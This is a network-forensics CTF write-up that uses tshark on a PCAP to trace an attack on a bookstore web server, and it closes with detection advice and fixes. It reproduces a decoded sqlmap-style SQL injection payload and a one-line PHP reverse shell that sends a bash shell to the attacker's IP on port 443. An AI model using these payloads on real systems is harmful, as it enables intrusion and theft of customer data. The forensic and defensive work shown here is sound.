# SQL Injection to Web Shell: Web Server Compromise PCAP Investigation

*Source: [Web Investigation](https://cyberdefenders.org/blueteam-ctf-challenges/web-investigation/), CyberDefenders (Network Forensics, Easy)*

| | |
|---|---|
| **Category** | Network forensics |
| **Evidence** | `WebInvestigation.pcap` (88,862 packets, ~30 MB, 47 minutes) |
| **Tools** | tshark, capinfos, 7-Zip, Python `urllib.parse`, VirusTotal |
| **Environment** | Google Colab (disposable cloud Linux runtime) |
| **MITRE ATT&CK** | [T1190](https://attack.mitre.org/techniques/T1190/) Exploit Public-Facing Application · [T1595.003](https://attack.mitre.org/techniques/T1595/003/) Wordlist Scanning · [T1110.001](https://attack.mitre.org/techniques/T1110/001/) Password Guessing · [T1505.003](https://attack.mitre.org/techniques/T1505/003/) Web Shell · [T1059.004](https://attack.mitre.org/techniques/T1059/004/) Unix Shell |
| **Date** | December 2026 |

## Summary

An alert reported an unusual spike in database queries and server load on the BookWorld online bookstore web server (73.124.22.98). The packet capture shows a single external host, **111.224.250.131** (China Telecom network, geolocated to Shijiazhuang, China), behind almost all of the traffic.

The attacker browsed the site, found that the search page **search.php** was vulnerable to SQL injection, and then ran an automated tool (sqlmap-style payloads) to list the databases and dump the **customers** table of `bookworld_db`, which holds names, email addresses, phone numbers and postal addresses. Separately, the attacker guessed directory names and found the hidden **/admin/** panel, logged in on the fourth attempt with the weak password `admin:admin123!`, and uploaded **NVri2vhp.php**, a PHP reverse shell that connects back to 111.224.250.131 on port 443.

The outcome is a confirmed customer data breach plus probable remote command execution on the web server. Four weaknesses made this possible: SQL injection in search.php, an admin panel reachable from the internet, a guessable admin password, and an upload form that accepts .php files.

## Scenario and objectives

A SOC alert flagged a spike in database queries and server resource usage on an online bookstore's web server, raising concern for customer data. A packet capture of the traffic was provided. The goals:

- Identify the attacker and the attack vector
- Determine what data was accessed
- Find out whether the attacker gained further access to the server

## Environment and setup

The lab archive was not opened on the local machine. It was uploaded unopened to a Google Colab notebook, a disposable cloud Linux runtime, and all analysis was done there. Lines starting with `!` in a Colab cell run as shell commands.

```bash
!apt-get -qq install -y tshark p7zip-full sleuthkit > /dev/null
!pip -q install volatility3
!7z x 170-WebInvestigation.zip -p<lab password> -olab
!ls -R lab
```

The Colab runtime is temporary, so the install cell is re-run at the start of every session. The archive extracted cleanly to `lab/temp_extract_dir/WebInvestigation.pcap`.

![Colab cells: tool installation, extraction and file listing](images/01-setup-extraction.png)

## Investigation

### 1. Capture triage: what is in the PCAP?

First, the big picture: capture metadata, which protocols are present, and which hosts talk to each other.

```bash
!capinfos lab/temp_extract_dir/WebInvestigation.pcap
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -qz io,phs
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -qz conv,ip
```

**Findings.** The capture holds 88,862 packets over 2,832 seconds (2024-03-15, 11:39:21 to 12:26:33). Almost everything is HTTP over TCP (83,418 frames). No database protocol appears: the database runs on the web server itself, so any SQL attack has to travel inside HTTP requests. The hierarchy also shows 4 `urlencoded-form` frames (HTML form submissions, typically logins) and 1 `mime_multipart` frame (a file upload), both worth following up.

![capinfos metadata for WebInvestigation.pcap](images/02-capinfos.png)

| Conversation | Frames | Bytes | Start (s) | Duration (s) |
|---|---|---|---|---|
| 111.224.250.131 ↔ 73.124.22.98 | 88,484 | 28 MB | 1334.97 | 1497.06 |
| 170.40.150.126 ↔ 73.124.22.98 | 256 | 39 kB | 35.92 | 2793.15 |
| 73.124.22.1 → 73.124.22.255 | 122 | 10 kB | 0.00 | 2823.53 (broadcast, one-way) |

73.124.22.98 is in every conversation because it is the web server that every visitor connects to (unlike a lateral-movement case, where the common host is often the attacker). 111.224.250.131 accounts for 88,484 of the 88,862 packets, which makes it the prime suspect, to be confirmed by checking who sends the requests.

![Protocol hierarchy (HTTP dominates; urlencoded-form and mime_multipart present) and the IPv4 conversation table](images/03-protocol-hierarchy-conversations.png)

### 2. Identifying the attacker and the vulnerable page

In HTTP only the client sends requests, so counting requests per source shows who is driving the traffic. The first requests from the suspect then show how the attack began.

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.request" -T fields -e ip.src -e ip.dst | sort | uniq -c

!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.request && ip.src == 111.224.250.131" \
  -T fields -e frame.number -e http.request.method -e http.request.uri | head -20
```

**Findings.** 111.224.250.131 sent 41,684 requests to the server, against 25 from 170.40.150.126 and none from the server itself. This confirms **111.224.250.131** as the attacker. Its first requests show a clear progression:

- **Frames 267–303:** normal browsing of the site (`/`, `about.php`, `contact.php`, `faq.php`).
- **Frames 315–335:** ordinary searches on `search.php` (test, war, book).
- **Frame 347:** `search=book%27`, a single quote added to see whether it breaks the SQL query (a probe, not yet an attack statement).
- **Frame 357:** `search=book%20and%201=1;%20--%20-`, decoded `/search.php?search=book and 1=1; -- -`, the first complete SQL injection statement. It is followed by the `1=2` and `OR 1=1` boolean tests.
- **Frame 426 onward:** long `UNION ALL SELECT` payloads with mixed XSS and command tests, the signature of an automated SQL injection tool such as sqlmap.

All injection attempts target the `search` parameter of **search.php**, the vulnerable script.

![HTTP request counts per source/destination, and the first 20 requests from 111.224.250.131 showing the move from browsing to SQL injection](images/04-requests-per-source.png)

### 3. Attacker origin

The attacker IP was looked up on VirusTotal (Details tab, Whois section). The address belongs to 111.224.128.0/17, AS4134 Chinanet (China Telecom), network name CHINANET-HE (Hebei province). The technical contact registered for this block is the China Telecom NOC at Shijiazhuang, and IP geolocation results also place 111.224.250.131 in **Shijiazhuang**, China.

> **Note.** Whois and geolocation describe the internet provider that owns the address block, not the person using it. Shijiazhuang is therefore an estimate of where the ISP routes this address, not a confirmed location of the attacker, who could also be using a proxy or a compromised host. (An earlier lookup during the investigation was mistakenly run on the neighbouring address 111.224.250.133; the figure below is the lookup of the correct address.)

![VirusTotal Details for 111.224.250.131: Whois and IP lookup placing the address in Shijiazhuang, China](images/05-virustotal-whois.png)

### 4. Database enumeration

Attack payloads are URL-encoded in the request, so they were decoded with Python before searching. In MySQL, the list of databases is stored in `INFORMATION_SCHEMA.SCHEMATA`, in a column called `schema_name`, so the request that reads the database list must contain `schema_name`.

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.request && ip.src == 111.224.250.131" \
  -T fields -e frame.number -e http.request.uri | grep -i "schema_name" | head -5 \
  | python3 -c "import sys, urllib.parse; [print(urllib.parse.unquote(l)) for l in sys.stdin]"
```

**Findings.** Frame 1520 is the request that lists the databases:

```sql
/search.php?search=book' UNION ALL SELECT NULL,CONCAT(0x7178766271,JSON_ARRAYAGG(CONCAT_WS(0x7a76676a636b,schema_name)),0x7176706a71) FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

The hex values are not hidden data. They decode to short marker strings (`qxvbq`, `zvgjck`, `qvpjq`) that the tool places around the stolen result, so that it can cut the answer out of the HTML page the server returns. They are written in hex to avoid quote characters in the injected query. Frame 426, seen earlier, is a generic automated probe that lists tables, not databases.

![Attacker URIs containing schema_name, decoded. Frame 1520 queries INFORMATION_SCHEMA.SCHEMATA](images/06-database-enumeration.png)

### 5. Data accessed: the customers table

To see which tables the attacker read, every decoded attacker URI was searched for `FROM <name>` and the results counted.

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.request && ip.src == 111.224.250.131" -T fields -e http.request.uri \
  | python3 -c "import sys, urllib.parse; [print(urllib.parse.unquote(l)) for l in sys.stdin]" \
  | grep -io "FROM [a-zA-Z_\`.]*" | sort | uniq -c
```

**Findings.** The application database is **bookworld_db**, with three tables queried: `admin`, `books` and `customers`. `DUAL` and `PG_SLEEP` entries are the automated tool's test payloads, not real data access.

![Tables named after FROM in the decoded attacker requests](images/07-tables-queried.png)

A matching table name alone does not prove that a table holds user data, so the columns requested from it were checked:

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.request && ip.src == 111.224.250.131" \
  -T fields -e frame.number -e http.request.uri \
  | python3 -c "import sys, urllib.parse; [print(urllib.parse.unquote(l)) for l in sys.stdin]" \
  | grep -iE "bookworld_db\.(customers|admin)|table_name=.(customers|admin)"
```

**Findings.** Frame 1622 selects the columns `address, email, first_name, id, last_name, phone` from `bookworld_db.customers`. This is personal customer information, so **customers** is the table containing user data, and its contents were extracted by the attacker.

![Frame 1622 dumps address, email, first_name, id, last_name and phone from bookworld_db.customers](images/08-customers-columns.png)

### 6. Hidden directory discovery

Directory guessing produces thousands of "404 Not Found" replies. Removing the 404s (and the search.php noise) leaves only paths that actually exist on the server.

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.response && ip.dst == 111.224.250.131 && http.response.code != 404" \
  -T fields -e http.response.code -e http.response_for.uri | grep -v "search.php" | sort | uniq -c | sort -rn | head -30
```

**Findings.** Besides the public pages, the server answered **/admin** (301 redirect), **/admin/login.php** (200, 4 times), **/admin/index.php** (200), **/admin/uploads/** (200) and **/admin/uploads/NVri2vhp.php** (500). The many 403 replies on `.htpasswd` and `.hta` variants are wordlist hits on protected files, which confirms automated directory brute forcing. The hidden directory is **/admin/**.

![Non-404 server responses to the attacker: /admin/, its login page, index and uploads folder exist; 403s show a wordlist scan](images/09-non-404-responses.png)

### 7. Admin login

Login forms are submitted as POST requests with URL-encoded fields, so the attacker's POST requests were listed with their form keys and values.

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "http.request.method == \"POST\" && ip.src == 111.224.250.131" \
  -T fields -e frame.number -e http.request.uri -e urlencoded-form.key -e urlencoded-form.value
```

**Findings.** Four login attempts were made on `/admin/login.php`: `admin:admin` (88664), `admin:changeme` (88677), `default:default` (88681) and **`admin:admin123!`** (88699). The next POST, frame 88757, goes to `/admin/index.php`, a page only reachable after logging in. Failed attempts stay on the login page, so the last attempt is the one that succeeded: **`admin:admin123!`**. This was a short default-password guess, not a large brute force.

![Attacker POST requests: four login attempts, the last followed by a POST to /admin/index.php](images/10-admin-logins.png)

### 8. Malicious upload

Frame 88757 is the `mime_multipart` frame seen in the protocol hierarchy, meaning a file upload. Its form header gives the file name, and a hex dump of the packet shows the file content.

```bash
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "frame.number == 88757" -T fields -e mime_multipart.header.content-disposition
!tshark -r lab/temp_extract_dir/WebInvestigation.pcap -Y "frame.number == 88757" -x | tail -40
```

**Findings.** The upload field `fileToUpload` carries **NVri2vhp.php**, Content-Type `application/x-php`, sent from the logged-in admin session (Referer `/admin/index.php`, `PHPSESSID` cookie). The file content is a one-line PHP reverse shell:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/\"111.224.250.131\"/443 0>&1'");?>
```

When the page is requested, the server opens an interactive bash shell and connects it to the attacker's machine on port 443 (chosen because it looks like normal HTTPS). The attacker then requested `/admin/uploads/NVri2vhp.php`, which returned 500 (section 6). This is consistent with the script being executed: a script that holds a connection open often ends in a server error once the request times out. This is an inference; the capture does not show the reverse connection itself.

![Frame 88757 upload of NVri2vhp.php and the hex dump showing the PHP reverse-shell payload](images/11-webshell-upload.png)

## Attack timeline

Frame numbers refer to the PCAP. The attacker's conversation starts at 1,335 s into the capture (about 12:01:36 capture time) and lasts about 25 minutes.

| Frame(s) | Stage | Event |
|---|---|---|
| 267–335 | Reconnaissance | Normal browsing of the site and ordinary searches on search.php |
| 347 | Probing | Single quote added to the search term to test for SQL errors |
| 357–404 | SQL injection (manual) | First injection statement (`book and 1=1; -- -`), followed by boolean tests (`1=2`, `OR 1=1`) |
| 426+ | SQL injection (automated) | sqlmap-style UNION payloads, tens of thousands of requests |
| 1520 | Database enumeration | Lists databases from `INFORMATION_SCHEMA.SCHEMATA` |
| 1622 | Data exfiltration | Dumps address, email, names and phone from `bookworld_db.customers` |
| (many) | Directory brute force | Wordlist scan; `/admin/`, `/admin/login.php` and `/admin/uploads/` found |
| 88664–88699 | Credential guessing | Four default-password attempts; `admin:admin123!` succeeds |
| 88757 | Web shell upload | NVri2vhp.php (PHP reverse shell) uploaded through `/admin/index.php` |
| after 88757 | Execution (inferred) | `/admin/uploads/NVri2vhp.php` requested, returns 500; reverse shell to 111.224.250.131:443 expected |

## Key commands and filters

| # | Command | Purpose |
|---|---|---|
| 1 | `tshark -r <pcap> -Y "http.request" -T fields -e ip.src -e ip.dst \| sort \| uniq -c` | Who sends the requests: identifies the attacker by request volume and direction |
| 2 | `tshark -r <pcap> -Y "http.request && ip.src == <attacker>" -T fields -e frame.number -e http.request.uri \| python3 -c "import sys, urllib.parse; [print(urllib.parse.unquote(l)) for l in sys.stdin]" \| grep -i "schema_name"` | Decodes URL-encoded payloads so SQL injection can be read and searched |
| 3 | `tshark -r <pcap> -Y "http.response && ip.dst == <attacker> && http.response.code != 404" -T fields -e http.response.code -e http.response_for.uri \| grep -v "search.php" \| sort \| uniq -c \| sort -rn \| head -30` | Hides 404 noise from directory brute forcing to reveal paths that exist |
| 4 | `tshark -r <pcap> -Y "http.request.method == \"POST\" && ip.src == <attacker>" -T fields -e frame.number -e http.request.uri -e urlencoded-form.key -e urlencoded-form.value` | Login attempts with the submitted username and password |
| 5 | `tshark -r <pcap> -Y "frame.number == 88757" -T fields -e mime_multipart.header.content-disposition`<br>`tshark -r <pcap> -Y "frame.number == 88757" -x` | Uploaded file name and raw content of the upload |

**Wireshark display filter equivalents:**

| Filter | Shows |
|---|---|
| `http.request && ip.src == 111.224.250.131` | All attacker requests |
| `http.request.uri contains "UNION" or http.request.uri contains "schema_name"` | SQL injection payloads |
| `http.response.code != 404 && ip.dst == 111.224.250.131` | Paths that exist |
| `http.request.method == "POST"` | Logins and uploads |
| `mime_multipart` | File uploads (then File > Export Objects > HTTP to save the file) |

## Lesson learned

**Read and prove the payload, do not match the pattern.** Frame 426 was the first long `UNION SELECT` request, and at first it looked like the database-listing request. Decoding it showed that it was a generic automated probe reading `table_name`, with unrelated XSS and command tests mixed in. The real database enumeration (frame 1520) was found by searching for the column that actually holds database names (`schema_name` in `INFORMATION_SCHEMA.SCHEMATA`). The same discipline applied to the customers table, where the dumped column list in frame 1622 proved that it holds personal data. In practice: URL-decode the requests, know which database object you are looking for, and confirm the finding with the data actually requested, not with the first request that looks right.

## Weaknesses exploited and how to fix them

| Weakness | Effect | Defense |
|---|---|---|
| SQL injection in search.php | Database listing and customer data dump | Parameterized queries (prepared statements) for all database access; input validation; a web application firewall as an extra layer |
| /admin/ reachable from the internet | Admin panel found by directory guessing | Restrict /admin/ to trusted IPs or VPN, returning 403 or 404 to everyone else (404 also hides that it exists). Renaming the path only adds obscurity |
| Weak admin password | Login on the fourth guess | Strong unique password, two-factor authentication, account lockout and alerting after failed logins |
| Upload form accepts .php | Web shell placed and executed on the server | Allow-list file types, check content not just extension, rename uploads, store them outside the web root, and disable script execution in the uploads folder |

These defenses are layered: a strong password would have stopped the admin takeover but not the data breach, which came from the SQL injection alone.

## Detection opportunities

- **Web logs / IDS:** request URIs containing `UNION SELECT`, `INFORMATION_SCHEMA`, `CONCAT(0x...`, or sqlmap marker patterns; a burst of thousands of requests to one page from a single IP.
- **Web logs:** many 404 and 403 replies in a short time from one IP (directory brute force), followed by 200 on an admin path.
- **Authentication:** several failed admin logins followed by a success from a new external IP.
- **Host / file integrity:** a new `.php` file in an uploads directory; outbound connections from the web server process to the internet on port 443.

## Limitations

- The location (Shijiazhuang) comes from Whois and IP geolocation of the provider's address block. It is an estimate of the ISP's location, not proof of where the attacker was.
- Execution of NVri2vhp.php is inferred from the 500 response to its URL and from the payload. The outgoing reverse-shell connection to port 443 was not observed in this capture.
- The admin table was referenced in the injection traffic, but no dump of its password column was identified, so the admin password is attributed to guessing, not to the SQL injection.
